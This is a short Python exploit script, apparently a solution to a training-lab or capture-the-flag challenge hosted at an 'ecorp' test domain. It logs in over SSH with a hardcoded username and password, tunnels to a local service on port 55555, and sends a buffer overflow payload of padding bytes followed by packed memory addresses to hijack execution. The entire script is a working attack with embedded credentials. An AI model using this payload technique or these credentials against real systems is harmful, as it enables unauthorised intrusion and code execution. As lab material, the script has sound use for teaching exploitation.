#!/usr/bin/env python3
import paramiko
import socket
import time
import struct
import sys

def connect_ssh(port):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "ecorp.cyber.epitest.eu",
        port,
        "intern",
        "EC0rp1sGr34t"

    )
    return client


def main():
    client = connect_ssh(int(sys.argv[1]))
    transport = client.get_transport()
    channel = transport.open_channel("direct-tcpip", ("127.0.0.1", 55555), ("127.0.0.1", 0))
    channel.settimeout(15)
    time.sleep(1); channel.recv(1024)
    channel.send(b'let me hack you ' + b'A'*176 + struct.pack('<I', 0x0804c03c) + b'$' + struct.pack('<I', 0x080494e1) + b'\n')
    time.sleep(8)
    print(channel.recv(65536).decode(errors='replace'))
    channel.close()
    client.close()

if __name__ == "__main__":
    main()
